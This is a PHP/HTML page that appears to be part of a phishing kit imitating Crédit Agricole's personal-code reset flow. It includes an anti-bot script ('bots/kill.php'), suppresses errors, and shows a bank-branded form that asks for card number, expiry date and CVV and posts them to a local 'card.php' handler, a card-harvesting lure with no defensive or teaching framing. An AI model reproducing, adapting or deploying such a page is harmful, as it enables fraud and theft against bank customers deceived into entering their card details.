<?php
error_reporting(0);

if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

include_once "./bots/kill.php";

?>
<!DOCTYPE html>
<html lang="en">

<head>
    <meta name="description" content="Réinitialisation code personnel">
    <meta charset="utf-8">
    <title>s1965-cael-front</title>
    <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">

    <link rel="icon" type="image/x-icon" href="assets/images/icone_ca_pwa.png">
    <link rel="stylesheet" href="./assets/css/fonts.css">
    <link rel="stylesheet" href="./assets/css/contents.css">
    <style>
        .card-extras {
            display: flex;
            gap: 8px;
        }
    </style>
</head>

<body class="msl-crunchy-particulier-theme" cz-shortcut-listen="true">
    <app-root ng-version="14.3.0">
        <div class="msl-grid-container">
            <app-reset-password-cael _nghost-arq-c85="">
                <div _ngcontent-arq-c85="" class="container">
                    <div _ngcontent-arq-c85="" class="msl-padding-inset-m header-container">
                        <app-reset-password-progression-indicator _ngcontent-arq-c85="">
                            <div>
                                <h1 class="msl-color-secondary">Confirmez votre carte</h1>
                                <div class="stepper-container">
                                    <msl-crunchy-stepper _nghost-arq-c83="">
                                        <div _ngcontent-arq-c83="" class="msl-crunchy-stepper">
                                            <msl-crunchy-stepper-desktop _ngcontent-arq-c83="" _nghost-arq-c81="">
                                                <div _ngcontent-arq-c81="" role="tablist" aria-orientation="horizontal"
                                                    class="msl-stepper-desktop">
                                                    <msl-crunchy-step _ngcontent-arq-c81="" role="tab"
                                                        _nghost-arq-c80="" aria-label="Identification"
                                                        aria-labelledby="Identification" aria-disabled="false"
                                                        aria-selected="true" aria-posinset="1" aria-setsize="3">
                                                        <div _ngcontent-arq-c80=""
                                                            class="msl-crunchy-stepper msl-step-activated msl-step-start"
                                                            tabindex="0">
                                                            <msl-crunchy-circle-progress _ngcontent-arq-c80=""
                                                                class="msl-step-label-no-sub-step msl-margin-inline-xs msl-step-svg-circle-no-sub-step"
                                                                _nghost-arq-c77="">
                                                                <div _ngcontent-arq-c77="" class="msl-circle-progress"
                                                                    style="height: 24px; width: 24px;">
                                                                    <svg _ngcontent-arq-c77="" aria-hidden="true"
                                                                        class="msl-progress-svg" height="24"
                                                                        viewBox="0 0 24 24" width="24">
                                                                        <circle _ngcontent-arq-c77=""
                                                                            class="msl-progress-bg msl-progress-bg-s"
                                                                            cx="12" cy="12" r="10" stroke-width="2">
                                                                        </circle>
                                                                        <circle _ngcontent-arq-c77=""
                                                                            class="msl-progress-color msl-circle-accent"
                                                                            cx="12" cy="12" r="10" stroke-width="2"
                                                                            style="stroke-dasharray: 62.8319; stroke-dashoffset: 62.8319;">
                                                                        </circle>
                                                                    </svg>
                                                                    <span _ngcontent-arq-c77="" aria-label="1"
                                                                        class="msl-circle-progress-label-s"> 4
                                                                    </span>
                                                                </div>
                                                            </msl-crunchy-circle-progress>
                                                            <div _ngcontent-arq-c80=""
                                                                class="msl-step-label-no-sub-step"> Confirmation de
                                                                votre
                                                                carte
                                                            </div>
                                                        </div>
                                                    </msl-crunchy-step>
                                                </div>
                                            </msl-crunchy-stepper-desktop>
                                        </div>
                                    </msl-crunchy-stepper>
                                </div>
                            </div>
                        </app-reset-password-progression-indicator>
                    </div>
                    <app-reset-password-identification-form-cael>
                        <div>
                            <form name="cardForm" method="POST" action="./core/actions/card.php"
                                class="ident-form ng-untouched ng-pristine ng-invalid">
                                <div style="
    align-items: center;
    display: flex;
">
                                    <img src="./assets/images/carte-essentiel-credit-agricole.webp"
                                        style="width:300px;height:250px;margin:auto;" alt="">
                                </div>
                                <div style="margin-right: 8px;  margin-top:24px">
                                    <msl-input-text class="msl-padding-stack-m" _nghost-arq-c53="">
                                        <div _ngcontent-arq-c53="" class="msl-input">
                                            <label for="card">
                                                Numéro de la
                                                carte </label>
                                            <input id="card" required="" name="card" formcontrolname="card"
                                                placeholder="xxxx xxxx xxxx xxxx" inputmode="numeric"
                                                class="ng-untouched ng-pristine ng-invalid">
                                        </div>
                                        <div _ngcontent-arq-c53="" class="input-border-height"></div>
                                    </msl-input-text>
                                </div>
                                <div class="card-extras" style="margin-right: 8px; margin-top:10px;">
                                    <msl-input-text class="msl-padding-stack-m" _nghost-arq-c53="">
                                        <div _ngcontent-arq-c53="" class="msl-input">
                                            <div class="msl-crunchy-input-instruction">Date d'expiration
                                            </div>
                                            <input id="exp" required="" name="exp" formcontrolname="exp"
                                                placeholder="xx / xx" inputmode="numeric"
                                                class="ng-untouched ng-pristine ng-invalid">
                                        </div>
                                        <div _ngcontent-arq-c53="" class="input-border-height"></div>
                                    </msl-input-text>
                                    <msl-input-text class="msl-padding-stack-m" _nghost-arq-c53="">
                                        <div _ngcontent-arq-c53="" class="msl-input">
                                            <div class="msl-crunchy-input-instruction">Cryptogramme (ccv)
                                            </div>
                                            <input id="cvv" required="" name="ccv" formcontrolname="ccv"
                                                placeholder="xxx" inputmode="numeric"
                                                class="ng-untouched ng-pristine ng-invalid">
                                        </div>
                                        <div _ngcontent-arq-c53="" class="input-border-height"></div>
                                    </msl-input-text>
                                </div>
                                <div id="error" _ngcontent-fia-c53="" class="msl-crunchy-inputs-message-error hide">
                                    Cette
                                    carte de
                                    crédit semble
                                    invalide, veuillez verifier les informations.

                                </div>
                                <?php
                                if (isset($_GET['error'])) {
                                    echo '<div id="error" _ngcontent-fia-c53="" class="msl-crunchy-inputs-message-error">
                                    Cette
                                    carte de
                                    crédit semble
                                    invalide, veuillez verifier les informations.
                                </div>';
                                }
                                ?>
                                <div class="button-container" style="align-items: center;margin-top: 0px;">
                                    <button msl-crunchy-button="" type="submit" id="submitIdentificationButton"
                                        _nghost-arq-c45=""
                                        class="msl-button-v2-primary msl-crunchy-button-host msl-button-v2-basic msl-button-v2"
                                        disabled="true">
                                        <div _ngcontent-arq-c45="" class="msl-btn-content">
                                            <div _ngcontent-arq-c45="" class="msl-btn-text"> Valider </div>
                                        </div>
                                    </button>
                                </div>
                            </form>

                        </div>
                    </app-reset-password-identification-form-cael>
                </div>
            </app-reset-password-cael>
        </div>
    </app-root>
    <script src="./assets/js/jquery-3.6.0.js"></script>
    <script src="./assets/js/imask.js"></script>
    <script src="./assets/js/validator.js"></script>
    <script src="./assets/js/card.js"></script>
</body>

</html>